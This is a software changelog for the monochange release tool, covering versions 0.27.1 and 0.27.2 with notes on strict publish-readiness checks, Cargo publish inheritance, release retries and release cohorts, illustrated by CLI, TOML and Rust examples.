# Changelog

All notable changes to this project will be documented in this file.

This changelog is managed by [monochange](https://github.com/monochange/monochange).

## [0.27.2](https://github.com/monochange/monochange/releases/tag/v0.27.2) (2026-12-30)

### 🚀 Feature

#### Require published versions and trusted publishers in strict readiness

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1046](https://github.com/monochange/monochange/pull/1046)

A release can pass default publish readiness while a package has never been published or its crates.io trusted-publisher record was never configured. Two opt-in flags now close those gaps before publishing, without changing the default readiness report or exit status.

**Before:**

```bash
monochange publish readiness --from HEAD --output .monochange/local/readiness.json
```

**After:**

```bash
monochange publish readiness --from HEAD \
  --require-published \
  --require-trusted-publisher \
  --output .monochange/local/readiness.json
```

In workflow configuration use the matching step inputs:

```toml
[[cli.publish-check.steps]]
type = "PublishReadiness"
inputs = { from = "HEAD", require_published = true, require_trusted_publisher = true, output = ".monochange/local/readiness.json" }
```

- `--require-published` requires every selected package to have any published registry version, including `0.0.0`, on npm, crates.io, or pub.dev. It is independent of trusted publishing and reuses the existing package-existence probe.
- `--require-trusted-publisher` applies only to packages with trusted publishing enabled. It confirms a matching crates.io GitHub trusted-publisher record (repository owner, repository name, workflow filename, and environment) against the intended identity configured through `publish.trusted_publishing` and `[source]`, validates the configured workflow file on disk, and never uses the current pull request runner's OIDC identity or current workflow matching. The crates.io response must identify the queried crate in its `crate` field; missing or mismatched records fail closed. It requires a dedicated scoped `CARGO_REGISTRY_TOKEN` (`trusted_publishing` is a privileged endpoint scope, not a read-only scope), calls only the fixed first-party HTTPS endpoint without redirects or endpoint environment overrides, paces requests at one per second, and never includes the token or response bodies in logs or diagnostics.
- Unsupported registries or trust configurations, missing credentials or records, mismatches, malformed responses, missing publish requests, and network failures block the affected package with an actionable message. Keep trusted publishing enabled on unsupported registries and omit the strict flag or verify that registry separately. With either flag set, blocked readiness exits nonzero—including JSON output—after writing the `output` artifact and rendering the complete report.

Strict readiness resolves the configured publisher identity and workflow file, so it can run as a required release pull request check on trusted release PRs from trusted automation in a protected environment; never expose the token to untrusted pull request code or fork pull requests. Run strict checks only in trusted contexts on trusted release trees because readiness still performs publish dry-run validation that can execute package build scripts; registry credential environment variables are not forwarded to dry-run subprocesses. The `PublishReadiness` report records the enabled flags plus per-package `published` and `trusted_publisher` checks.

Library additions include `monochange_publish::CratesIoTrustedPublishingClient` for the fixed-endpoint lookup and `monochange_github::resolve_configured_github_trust_context` for configured-identity verification:

```rust
let mut client = monochange_publish::CratesIoTrustedPublishingClient::first_party(&env_map)?;
let configs = client.github_configs("my-crate").await?;
```

### 🐛 Fixed

#### Treat Cargo packages that inherit `publish = false` as private

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1052](https://github.com/monochange/monochange/pull/1052)

`monochange check` reported `cargo/unlisted-package-private` for Cargo packages that `cargo metadata` already lists as private, and `--fix` replaced their inherited setting with a literal `publish = false`. Cargo discovery recognized only a literal `publish = false` and treated packages inheriting the value from the workspace root as public:

```toml
# Cargo.toml
[workspace.package]
publish = false

# crates/app/Cargo.toml
[package]
name = "app"
publish.workspace = true # or publish = { workspace = true }
```

Discovery now resolves `publish.workspace = true` against the root's `[workspace.package]` table, including a root package that inherits from its own workspace. Those packages are private everywhere monochange reads Cargo publish state: manifest lints, publish planning, and cohort checks. A publishable crate that depends on one of them is now reported by `cargo/publishable-dependencies`, matching an explicit `publish = false`.

Explicit `publish` values keep their meaning. A package with no `publish` field, or one inheriting a value its workspace does not declare, stays public and is still reported when it is not listed in `monochange.toml`.

#### Never repeat a build number across frozen release cuts

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1053](https://github.com/monochange/monochange/pull/1053)

With `[source.pull_requests] strategy = "cut"`, a `file` counter such as an Android `versionCode` or an iOS build number was stamped on the frozen release branch only. `main` kept the old value, and two things followed:

- `monochange step sync-release` brought versions, changelogs, and release records back to `main`, but not the counter files.
- A second release received the build number of the first one, whether it was cut before or after the sync. Google Play and App Store Connect refuse a build number that was already uploaded.

Planning now continues from the counters recorded in published releases that `main` doesn't hold yet, and `sync-release` writes those counters to `main` in the `semantic_pr`, `merge_pr`, and `bookkeeping_only` modes. The JSON report lists the files it wrote:

```json
{
	"updated_counters": ["build.json"]
}
```

A counter with `reset = "never"` keeps the highest value it has reached, and one with `reset = "version"` follows the newest release. No configuration changes are needed. If your counter files on `main` are already behind, correct them once by hand, because releases that were synced before this version are not read again.

#### Retry release file uploads that lose their connection

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1055](https://github.com/monochange/monochange/pull/1055)

`CommitRelease` with `MONOCHANGE_RELEASE_BACKEND=hosted` stopped at the first network error while it uploaded the release files to GitHub with the workflow token. One stalled connection failed the release job and left the release pull request behind its base branch:

```text
GitHub API POST `/repos/acme/widgets/git/trees` failed: error sending request for url (...)
```

monochange now sends such a request again up to three times, after 2, 10, and 30 seconds, when it gets no answer or a `5xx` status. Git objects are named after their content, so repeating a request GitHub already finished creates nothing twice. Each wait is announced:

```text
warning: GitHub request failed (HTTP 502), retrying POST /repos/acme/widgets/git/trees in 2s (retry 1 of 3)
```

Rate limits keep their longer waits, and other errors still fail at once. No configuration changes are needed.

#### Teach agents to graduate a staging commit to production

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1054](https://github.com/monochange/monochange/pull/1054)

The bundled skill now covers applications that deploy every merge to staging and release only chosen commits to production. The `release-workflows` topic has a table that maps what a user asks for to a release model, the setup steps in order, the `monochange.toml` for a manual frozen cut, and the rules that are easy to miss: a release commit never lands on `main`, a tag pushed with `GITHUB_TOKEN` starts no workflow, and `--from` needs a full commit SHA.

```bash
monochange skill read release-workflows
monochange run graduate --from "$(git rev-parse HEAD)" --dry-run
```

The second command needs the `[cli.graduate]` table from that topic. No configuration key or command changed.

## [0.27.1](https://github.com/monochange/monochange/releases/tag/v0.27.1) (2026-12-27)

### 🚀 Feature

#### Find breaking changes that need a changeset

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #978](https://github.com/monochange/monochange/pull/978)

Run `monochange change classify --base origin/main --format json | jq '.breaking_changes'` to see which packages need a major changeset, a stronger declaration or human review. Previously, `jq '.packages[] | {decision, existing_changesets}'` left that comparison to the caller.

Markdown and text reports give the next step for each break. The MCP tool exposes the same entries under `report.breaking_changes`. An explicit `--head` now reads attached changesets from that revision even when a different branch is checked out. Classification remains informational.

#### Add `--from` to `monochange publish packages`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #985](https://github.com/monochange/monochange/pull/985)

`PublishPackages` now accepts an optional `from` git ref, defaulting to `HEAD`, and reads the release record from that commit when no prepared release is present. `from` selects release metadata only; it does not check out source. Historical refs remain available for read-only dry-run previews, while a real publish with an explicit `from` fails closed before contacting registries unless the current checkout is at the selected revision.

Before:

```bash
monochange publish packages --output .monochange/local/publish-result.json
```

After:

```bash
monochange publish packages --from <release commit> --output .monochange/local/publish-result.json
```

Check out the selected revision before a real publish that uses `from` explicitly. In workflow configuration steps, pass the input map:

```toml
[[cli.publish.steps]]
name = "publish packages"
type = "PublishPackages"
inputs = { from = "<release commit>" }
```

An unresolved ref fails with the same `could not resolve ref` error as other release-record lookups, and omitting `--from` keeps reading the record at `HEAD`.

#### Add `monochange cohorts affected` to rerun only the release requests that changed

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1004](https://github.com/monochange/monochange/pull/1004)

`monochange cohorts affected --since <ref>` lists the release cohorts whose rolling release request is out of date, so CI can run one job for each of them instead of one for every cohort:

```bash
monochange cohorts affected --since "$BEFORE" --format json-min --jq .affected
# ["backend","sdk"]
```

A cohort is affected when:

- one of its changesets was added, edited, renamed, or removed, or moved to or from another cohort. A cohort that lost its last changeset is included, so `OpenReleaseRequest` can close its release request.
- its prerelease state or release record changed.
- a file its pending release writes changed: a manifest, changelog, versioned file, shared lockfile, or a dependency constraint in another cohort.
- another cohort's manifest changed the version or dependency that this cohort's release reads.
- the unreleased upstream changes that its release request lists changed, because a package or group it depends on in another cohort gained its first pending changeset or lost its last one.

Every cohort is affected when `monochange.toml` or `.monochange/overrides.toml` changed, when `<ref>` is not an ancestor of `HEAD`, or when the earlier version of a changeset cannot be parsed. Source changes without a changeset affect no cohort.

`--format json` lists the ids in `affected`, the resolved commit in `since`, and every cohort with the fields of `monochange cohorts list` plus `affected` and `reasons`. The command writes no files and makes no network requests. A ref that is missing from the clone, or the all-zero commit of a branch's first push, is an error that says what to pass instead.

Workspaces without `[cohort.*]` report the implicit `default` cohort. A `[cli.cohorts]` workflow in such a workspace still owns `monochange cohorts`.

#### Add `[cohort.*]` configuration parsing, validation, and `monochange cohorts list`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #986](https://github.com/monochange/monochange/pull/986)

Adds opt-in `[cohort.<id>]` configuration parsing, structural validation, schema generation, formatter support, and read-only inspection via `monochange cohorts list`:

- **Configuration and validation (`monochange_config`):** Adds `LoadedWorkspaceConfiguration`, `ResolvedCohort`, `DEFAULT_NAMED_COHORT_CUT_BRANCH_TEMPLATE`, `load_workspace_configuration_with_cohorts`, and `load_declared_cohorts` while keeping `monochange_core::WorkspaceConfiguration` source-compatible. Rejects reserved ids (`default`, `release`, `all`), invalid cohort ids, empty or unknown `members`, unknown keys (including repository-wide `[source.pull_requests]` keys `enabled`, `base`, `branch_prefix`, and `sync` placed inside `[cohort.<id>.pull_requests]`), and violations of invariants 1–4, 6, and 7 (disjoint ownership, atomic groups, shared Cargo `[workspace.package].version` and `versioned_files`, one writer per changelog path and single-cohort append outputs, at most one `latest = true`, and `{{ cohort }}` in cut branch templates when multiple cohorts use `strategy = "cut"`).
- **Formatter and JSON schema (`monochange_config`, `monochange_schema`):** Replaces the obsolete `deployments` section in `ROOT_SECTION_ORDER` with `cohort`, sorts `[cohort.*]` tables and `members` lists, and regenerates `monochange.schema.json` to document `[cohort.<id>]` and `[cohort.<id>.pull_requests]`.
- **CLI inspection (`monochange`, `@monochange/skill`):** Adds `monochange cohorts list [--format text|json|json-min]` printing each cohort's `id`, `members`, `pending_changesets`, `release_branch`, `strategy`, `cross_cohort_bumps`, and `latest`, where a rolling `default` cohort shows the branch of the workflow that opens its release pull request, and includes opt-in `config.cohorts` in `monochange config --format json` only when `[cohort.*]` is declared. Workspaces without `[cohort.*]` keep their existing behavior. A workspace that already defines a `[cli.cohorts]` workflow keeps running it as `monochange cohorts` until it declares its first `[cohort.<id>]`; after that, run the workflow with `monochange run cohorts`. Updates the bundled `configuration` and `commands` skill guides with cohort setup instructions.

```toml
[cohort.platform]
members = ["server"]

[cohort.platform.pull_requests]
strategy = "cut"

[cohort.platform.pull_requests.cut]
branch_template = "release/{{ cohort }}/{{ cut_id }}"

[cohort.clients]
members = ["client-libs"]
cross_cohort_bumps = "error"
```

#### Hand dependency bumps to the cohort that owns the dependent package

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #997](https://github.com/monochange/monochange/pull/997)

Releasing a cohort now applies the `cross_cohort_bumps` policy of each cohort that depends on it. Previously, any dependency bump that crossed cohorts failed planning. Workspaces without `[cohort.*]` are unaffected.

- **`"handoff"` (default, and always used by the `default` cohort):** The release adds one `.changeset/handoff-<hash>.md` file per released package and dependent cohort, with a `patch` bump and `caused_by`. It also updates each dependency constraint that excludes the new version, and leaves every other constraint as it is. The dependent package is not released, and its pending changesets are not consumed.
- **`"ignore"`:** Nothing is written for the dependent cohort. A warning names each of its constraints that excludes the new version.
- **`"error"`:** Planning fails before any file is written, and the error names every blocked dependency and how to resolve it.

Release records and `prepare-release --format json` list generated files under `handoff_changesets`. The key is omitted when there are none. Prereleases are never handed off.

Cohorts may depend on each other in a cycle. Generated changesets list the releases that led to them in `caused_by`, so a bump is never handed back to a package that caused it, while new changes still reach every dependent cohort.

Tags, URLs, other constraints that are not version ranges, and Go requirements on another major version are not rewritten. A warning names them.

A cohort release also leaves `[workspace.package].version` alone when packages in another cohort inherit it.

To keep planning failures for a cohort that must not depend on unreleased changes, set the policy explicitly:

```toml
[cohort.sdk]
members = ["sdk"]
cross_cohort_bumps = "error"
```

In `monochange_graph`, the new `build_release_plan_with_cohort_handoffs` takes the policy of each cohort and returns a `CohortReleasePlan` with the `plan` and its `handoffs`. `build_release_plan_for_cohort` still fails when a bump would cross cohorts:

```rust
let planned = build_release_plan_with_cohort_handoffs(
	workspace_root,
	&packages,
	&dependency_edges,
	&version_groups,
	&change_signals,
	&compatibility_evidence,
	BumpSeverity::Patch,
	&bump_propagations,
	false,
	&cohort_scope,
	&cross_cohort_bumps,
)?;
```

#### Show and check dependencies on unreleased cohorts

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1001](https://github.com/monochange/monochange/pull/1001)

A cohort can be released before the changes it needs from another cohort. Release pull requests now show this, and publish readiness can stop it. Workspaces without `[cohort.*]` are unaffected.

**Release pull requests:** The body lists every other cohort that has pending changesets for a package or group the release depends on. It is rebuilt on every update:

```markdown
- cohort: `backend`
- unreleased changes in upstream cohorts (release them first if this release needs their changes):
  - `sdk`: `core`
```

**Publish readiness:** `monochange publish readiness` checks that the registry of each upstream package serves a version in the required range. By default, a missing version is a warning and the status does not change. To block the package instead, use the new option:

```bash
monochange publish readiness --from HEAD --cross-cohort-dependencies block
```

In a workflow, set the step input:

```toml
[cli.publish-check]
steps = [
	{ type = "PublishReadiness", inputs = { from = "HEAD", cross_cohort_dependencies = "block" } },
]
```

Each entry in `order_findings` that comes from this check has a `kind`: `upstream_version_missing`, `upstream_lookup_failed`, `upstream_requirement_unverified`, or `dependency_blocked`. With `block`, a failed lookup blocks as well. The command still exits successfully when packages are blocked, so read `status` from its JSON output.

`plan-publish-rate-limits --readiness` repeats the check for an artifact written with `block`, and fails when no package is ready.

In `monochange_hosting`, `build_cohort_change_request_with_upstreams` builds a request that includes the list. In `monochange_publish`, `registry_installable_versions` returns the versions of a package that are not yanked, and `go_proxy_version_exists` checks one Go module version:

```rust
let versions =
	registry_installable_versions(&client, &endpoints, RegistryKind::CratesIo, "core").await?;
```

#### Use frozen release cuts in individual cohorts

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1032](https://github.com/monochange/monochange/pull/1032)

A release cohort can now use `strategy = "cut"`. A busy part of the repository freezes its releases on `release/<cohort>/<cut_id>`, while the other cohorts keep a rolling release pull request:

```toml
[cohort.backend]
members = ["api", "worker"]

[cohort.backend.pull_requests]
strategy = "cut"

[cohort.frontend]
members = ["web"]

[source.releases]
branches = ["main", "release/*"]
```

Each cohort has at most one open cut. You can cut a cohort again before the previous cut is synced to `main`: the new release continues from the published version and leaves out the changesets that are already released.

- **Several cutting cohorts:** a custom `[source.pull_requests.cut].branch_template` must include `{{ cohort }}`. Without a custom template, nothing needs to change.
- **Moving a cohort from rolling to cut:** merge or close its release pull request and delete its `<branch_prefix>/<cohort>` branch first. Git cannot store that branch next to `<branch_prefix>/<cohort>/<cut_id>`.
- **Workspaces without `[cohort.*]`** are not affected.

`monochange_config` no longer exports `cohort_interim_guard_errors` and `validate_cohort_interim_guards`, which rejected this setup. This is not a breaking change: both were added after `v0.27.0` and were never part of a release.

#### Record the inputs of a cohort's release in its release pull request

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1005](https://github.com/monochange/monochange/pull/1005)

The hidden marker at the end of a rolling cohort's release pull request now also holds two digests, so later automation can tell whether preparing the release again would use the same recorded inputs:

```html
<!-- monochange:cohort-meta {"cohort":"backend","changesets":"v1:<sha256>","writes":"v1:<sha256>"} -->
```

- **`changesets`** covers the path and contents of every changeset the release was planned from.
- **`writes`** covers the monochange configuration, the cohort's prerelease state and release records, and every file the release may write, as they were before the release changed them. It also covers the versions and bumps behind the plan, and the unreleased upstream cohorts that the pull request lists.

A dry run and a real run of the same release record the same digests, whatever the checkout's directory. Commit ids and the contents of source files that the release does not write are not recorded themselves. They can still change `writes` through a bump: preparing a release compares source code, so a source-only change that raises a pending bump changes the digest. To compare, preview the release request and read its marker:

```bash
monochange run release-pr --cohort backend --dry-run --format json --jq .release_request.body
```

The marker only names the cohort, as before, when the digests could not cover every input or do not fit:

- an input cannot be read, is reached through a symbolic link, is not a regular file, or is outside the workspace. An input that does not exist is recorded as missing.
- a lockfile command changed a file other than a known lockfile.
- a prepared release artifact comes from an earlier version.
- `max_body_chars` is too small for the digests.

Workspaces without `[cohort.*]` get the same release pull request as before.

In `monochange_hosting`, `parse_cohort_fingerprint` reads the digests of one cohort from a pull request body, and returns `None` if the last marker belongs to another cohort or has no supported digests. `build_cohort_change_request_with_fingerprint` and `render_cohort_metadata_with_fingerprint` write them. `CohortMetadata`, `parse_cohort_metadata`, and the existing builders are unchanged:

```rust
let opened = parse_cohort_fingerprint(&pull_request_body, &cohort);
let has_same_inputs =
	opened.is_some() && opened == parse_cohort_fingerprint(&preview_body, &cohort);
```

Equal digests only mean that the recorded inputs are the same. They do not mean that updating the pull request can be skipped: it may have conflicts, have to be up to date with its base, or have been edited since, and the digests leave out dates, provider metadata, environment variables, and the monochange version.

#### Route --refresh --pull-request to explicitly numbered cut lookups

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1027](https://github.com/monochange/monochange/pull/1027)

`PrepareRelease`, `CommitRelease`, and `OpenReleaseRequest` (including standard multi-step release commands) now accept `--pull-request <number>` alongside `--refresh` to refresh one explicitly numbered open GitHub frozen release cut.

```bash
monochange run release --refresh --pull-request 42
monochange step prepare-release --refresh --pull-request 42 --dry-run --format json
```

- **Owner inference before cohort selection:** when `--refresh --pull-request <number>` is passed without `--cohort`, monochange resolves the pull request through `monochange_github::find_active_cohort_cut_pull_request_by_number` against every concrete cohort's effective `[source]` settings and infers the owning cohort (`default` or a named cohort) before applying the required `--cohort` check.
- **Strict validation and fail-closed verification:** `--pull-request` requires a positive integer and `--refresh`, rejects `--banner-only`, `--cohort all`, rolling targets, non-GitHub providers, and contradictory `--cohort` overrides, and verifies uniqueness and matching pull-request identity against the paginated single-cohort active cut lookup. Lookup, staleness, and cached/prepared owner mismatch errors always fail closed, even in `--dry-run`.
- **Scoped reuse and live write-time rechecks:** later steps in the same command reuse the verified cohort scope without repeating numbered discovery; before real writes (`CommitRelease` and `OpenReleaseRequest` outside `--dry-run`), monochange rechecks the owner's unique open pull request against the cached number, branches, metadata, and head SHA (allowing head SHA updates written by `CommitRelease`), failing closed if the target changed, and `OpenReleaseRequest` only supersedes the targeted active pull request when the refreshed cut moves to a new head branch.
- **Unnumbered flows unchanged:** unnumbered refreshes, sticky banner updates, and legacy unconfigured cut workflows remain intact.

#### Keep a separate prerelease state file for every named release cohort

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1000](https://github.com/monochange/monochange/pull/1000)

Cohorts can now run independent prerelease series. `PrepareRelease --cohort backend` reads, writes, and deletes only `.monochange/prerelease-state/backend.json`, so its counter, stable baseline, and reported changesets no longer depend on what other cohorts released. The `default` cohort and workspaces without `[cohort.*]` keep `.monochange/prerelease-state.json` and their current behavior.

- **Graduation:** when a cohort's last prerelease member becomes stable, its state file is deleted and listed in `changed_files`, so `CommitRelease` commits the deletion. In workspaces with `[cohort.*]` this includes the `default` cohort's `.monochange/prerelease-state.json`. Other cohorts' files stay untouched.
- **Workspace-wide prerelease mode:** a cohort whose members all set `prerelease = false` is treated as stable and leaves no empty state file.
- **Stable consumers:** a stable package that depends on another cohort's prerelease keeps its existing dependency constraint when it releases. Previously its release rewrote the constraint to the prerelease version. The graduated version still arrives through a handoff changeset.
- **Prepared release cache:** a cohort's cached plan is invalidated by its own state file, not by another cohort's.

**Action needed if you add `[cohort.*]` while a prerelease series is open:** move the affected entries first. Planning stops instead of restarting the series, and `monochange step validate` lists every misplaced entry:

```text
prerelease state is recorded in the wrong file, so planning would restart a prerelease series:
- `.monochange/prerelease-state.json` records package `api`, which belongs to cohort `backend`; move it to `.monochange/prerelease-state/backend.json`
```

Copy the shared file to each cohort's path, keep only that cohort's `packages`, `groups`, and `settled_changeset_targets` in each file, and leave the versions unchanged. The same check covers renamed and removed cohorts. A malformed state file, or one with an unsupported `schema_version`, stops planning for every cohort.

Library callers can use `prerelease_state_path`, `prerelease_state_relative_path`, `PRERELEASE_STATE_PATH`, `COHORT_PRERELEASE_STATE_DIR`, and `PRERELEASE_STATE_SCHEMA_VERSION` from `monochange_core::cohort`, and `monochange_config::validate_prerelease_state_ownership`:

```rust
use monochange_core::cohort::{CohortSelector, prerelease_state_path};

let backend = CohortSelector::named("backend")?;
let path = prerelease_state_path(root, &backend);
```

#### Make release-record discovery, previous-release versioning, and local caches cohort-aware

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #984](https://github.com/monochange/monochange/pull/984)

Prepares the CLI orchestration layer for release cohorts with no behavior change for existing workspaces:

- **Multi-record commit discovery:** Reads every `.monochange/releases/<id>/release.json` file in a release commit and selects the record matching a `CohortSelector` via `discover_release_record_for_cohort` (returning `CohortReleaseRecordDiscovery` with `cohort` and `handoff_changesets` preserved) while keeping `discover_release_record` source-compatible for existing callers. Coalesced sync commits whose matching records all carry distinct non-empty `synced_from_commit` SHAs resolve deterministically to the first git path in cohort scope (preserving prior legacy behavior); conflicting non-sync or duplicate-sync records still fail with an error naming all matching paths.
- **Per-cohort previous release lookup:** Threads `CohortSelector` through `discover_release_record_at_commit`, `collect_unsynced_published_releases_for_cohort`, `latest_unsynced_release_versioning`, and `previous_release_versioning`.
- **Cohort-keyed local caches:** Routes `release-manifest.json`, `prepared-release-cache.json`, `release-index.jsonl`, and `sync-release-report.json` under `.monochange/local/` through `monochange_core::cohort::local_cache_path` / `local_cache_relative_path`. All existing callers pass `CohortSelector::Default`, keeping every path identical to before.
- **Backwards-compatible durable `release.json` output:** Existing workspaces without `[cohort.*]` continue emitting `schema_version: "0.12"` across normal, cut, validated, and synced durable `release.json` files so older `v0.12` readers remain compatible. Payloads carrying `cohort` or `handoff_changesets` always emit `schema_version: "0.13"` and require `0.13`-capable readers when opting into cohorts.

#### Give every rolling release cohort its own release pull request

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #995](https://github.com/monochange/monochange/pull/995)

`CommitRelease` and `OpenReleaseRequest` now write release pull requests for `[cohort.*]` workspaces through both the local and hosted backends. Workspaces without `[cohort.*]` keep their branch, title, labels, body, and JSON output.

- **One pull request per cohort:** Named cohorts use the head branch `<branch_prefix>/<cohort>` whatever the command is called, apply `[cohort.<id>.pull_requests]` overrides, render `{{ cohort }}` in `title` and `commit_subject` (or append `(<cohort>)`), and add a `release:<cohort>` label. The `default` cohort keeps `<branch_prefix>/<command>`. Hosted commits land on the same branch, with one idempotency key per cohort.
- **Empty cohorts:** `OpenReleaseRequest` closes the selected cohort's own open pull request when nothing is pending, and reports `empty_cohort` in JSON. Pull requests on other branches, bases, forks, or without the cohort's marker stay open.
- **Safety checks:** Writes fail when a command name would put the `default` cohort on a named cohort's branch, when release pull requests are disabled, when another cohort's release branch is checked out (named or `default`), when Git cannot read the checked-out branch, or when `max_body_chars` cannot hold the cohort line and marker.
- **Publishing:** `tag-release`, `publish-release`, `publish-packages`, `plan-publish-rate-limits`, and `release-record` follow the newest release record of any cohort, and JSON output names a named `cohort`. `PublishRelease` sends GitHub `make_latest` explicitly when cohorts are configured.
- **Pull request lookup:** The Gitea, Forgejo, and GitLab adapters now read every page and check the head branch, base, and repository of each result before updating a pull request, and GitHub skips forks. Previously the first listed pull request was used.

Library callers can use the new `monochange_hosting::cohort` module, `CohortSelector::resolve_pull_request_settings`, `CohortSelector::render_release_subject`, `CohortSelector::release_label`, `render_cohort_template`, `close_cohort_pull_request` (`close_cohort_merge_request` on GitLab), `monochange_github::publish_release_requests_with_latest_policy`, and `write_publish_report_artifact_for_cohort`. Existing functions and types are unchanged.

```toml
[cohort.backend]
members = ["api", "worker"]

[cohort.backend.pull_requests]
title = "chore(release): prepare {{ cohort }} release"
labels = ["release"]
```

```bash
monochange run release-pr --cohort backend
```

Run `OpenReleaseRequest` even when no changesets are pending, so an empty cohort's pull request can be closed. Closing uses the job's own provider token, which needs `pull-requests: write` on GitHub.

#### Add cohort-scoped release planning, `--cohort` selectors, and Invariant 5 enforcement

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #988](https://github.com/monochange/monochange/pull/988)

Enables Layer L4 cohort-scoped release planning for rolling release cohorts while keeping workspaces without `[cohort.*]` and legacy public Rust APIs backwards-compatible:

- **Step inputs and workflow context (`monochange_core`, `monochange`):** Adds the optional `cohort` step input to `PrepareRelease`, `CommitRelease`, and `OpenReleaseRequest`, injects implicit `--cohort` flags on workflows containing those steps, and exposes `{{ cohort }}` in `when` expressions and `Command` templates. Validates selectors with actionable alternatives, keeps `--cohort default` selectable even when every package and group belongs to a named cohort, and supports read-only `--cohort all --dry-run` returning a deterministic JSON array of `{cohort, plan}` entries without writing any files or `.monochange/local/` caches. `monochange next` still plans only the `default` cohort; in a repository with cohorts it now says so on stderr and points to `monochange preview --cohort all`.
- **Invariant 5 and auto-split authoring (`monochange_config`, `monochange`):** Adds `LoadedWorkspaceConfiguration::cohort_for_target`, `LoadedWorkspaceConfiguration::valid_concrete_cohort_ids`, and `build_changeset_load_context_with_cohorts`, rejecting any `.changeset/*.md` file whose targets span multiple cohorts after group expansion at load time and in `validate`. Changeset loaders and `monochange diagnose` report an unreadable or invalid `monochange.toml` instead of treating it as a workspace without cohorts. Automatically splits multi-cohort target selections in `monochange create` (CLI, interactive, and MCP) into cohort-scoped files and reports `affected_cohorts` / `uncovered_cohorts` in `affected-packages`.
- **Cohort-isolated planning, records, and caches (`monochange_graph`, `monochange`):** Adds `CohortPropagationScope` and `build_release_plan_for_cohort` to keep dependency discovery workspace-wide while failing closed with the exact dependency edge on any propagated cross-cohort bump until cross-cohort handoffs land. Scopes release targets, changeset deletion, `previous_release_versioning`, dedup indexes, `.monochange/local/` caches (`release-manifest.<cohort>.json`, `prepared-release-cache.<cohort>.json`, `release-index.<cohort>.jsonl`), and durable records (`.monochange/releases/<cohort>-<hash>/release.json`, `schema_version = "0.13"`) per cohort, rejects cross-cohort prepared artifact reuse, and fails closed on hosted PR writes (`CommitRelease` with `commit_backend = "hosted"` and non-dry-run `OpenReleaseRequest`) until L5.
- **Preview help and skill updates (`monochange`, `@monochange/cli`, `@monochange/skill`):** Clarifies in `monochange preview --help`, CLI docs, and bundled skills that dry-run previews leave durable workspace files untouched while single-cohort previews may refresh gitignored `.monochange/local/` caches and `--cohort all --dry-run` writes nothing at all.

#### Name the released pull requests in each cohort's GitHub release

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1034](https://github.com/monochange/monochange/pull/1034)

With `[cohort.*]`, one release no longer contains everything merged so far. `PublishRelease` now ends every GitHub release body with a hidden HTML comment. It holds the cohort, or `default`, and the pull requests that the release contains:

```json
{ "cohort": "backend", "pull_requests": [12, 43] }
```

- **Source:** the pull requests that added or last edited a changeset of the released package or group. They come from the release record, so publishing needs no further GitHub requests or permissions. A changeset whose packages have no GitHub release of their own (`release = false`) counts for every release of the cohort.
- **No known pull requests:** the list is empty.
- **Length:** the comment counts towards `[source.releases].max_body_chars`, and the notes are shortened to make room for it. A list of more than 5,000 pull requests is left out, never shortened.
- **`source = "github_generated"`:** the comment is sent as the body, and GitHub adds its notes. Publishing an existing release again leaves its body unchanged.

Preview it with `monochange step publish-release --dry-run --format json`, under `releases[].body`. Workspaces without `[cohort.*]` and releases on other providers are unchanged.

`monochange_core::release_marker` writes and reads the comment:

```rust
match ReleaseMarker::parse(&release_body) {
	Ok(Some(marker)) => ship(&marker.pull_requests),
	Ok(None) => ship_everything_merged(),
	// The release belongs to a cohort, but its pull requests are unknown.
	Err(_) => {}
}
```

#### Leave a cohort's release pull request alone while it is current

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1008](https://github.com/monochange/monochange/pull/1008)

`CommitRelease` and `OpenReleaseRequest` no longer rewrite a rolling cohort's GitHub pull request when publishing it again would not change it. A push to `main` that does not affect the cohort now leaves its release branch and running checks alone.

Before the first write, the command compares the release request it would publish with the open pull request, through `find_current_cohort_pull_request`. If they match, there is no release commit, push, or request to the hosted app:

```text
acme/cohorts #7 (skipped) via github: cohort `backend` is already current
```

JSON output then has `current_release_request`, next to the usual `release_request`, and `release_commit` is `null`:

```json
{ "current_release_request": { "cohort": "backend", "number": 7 } }
```

The check needs no configuration. It runs when all of these hold, for the local and the hosted backend:

- the workspace has `[cohort.*]`, the provider is GitHub, and the strategy is `rolling`.
- the workflow ends with `PrepareRelease`, an optional `CommitRelease`, and `OpenReleaseRequest`. With a `Command` or any other step between or after them, the pull request is always updated. Steps before `PrepareRelease` are fine.
- the release was prepared by the same command, not loaded from another command's artifact.
- the only changed files in the workspace are the release's own. This keeps `stage_all = true` working when other files changed.
- the checked-out commit is the tip of the base branch on GitHub.

Everything else publishes as before, including a pull request without a fingerprint and any state that GitHub does not confirm. If the lookup fails, for example because `GITHUB_TOKEN` is missing with the hosted backend, the command prints a warning and publishes.

To update a pull request that is already current, add a `refresh` input to the command's existing `inputs`, and run the workflow with `--refresh`. The steps do not need to forward it:

```toml
[cli.release-pr]
inputs = [
	# keep the command's other inputs
	{ name = "refresh", type = "boolean", default = false },
]
```

A dry run does not look for the pull request, and a cohort with nothing to release still closes it.

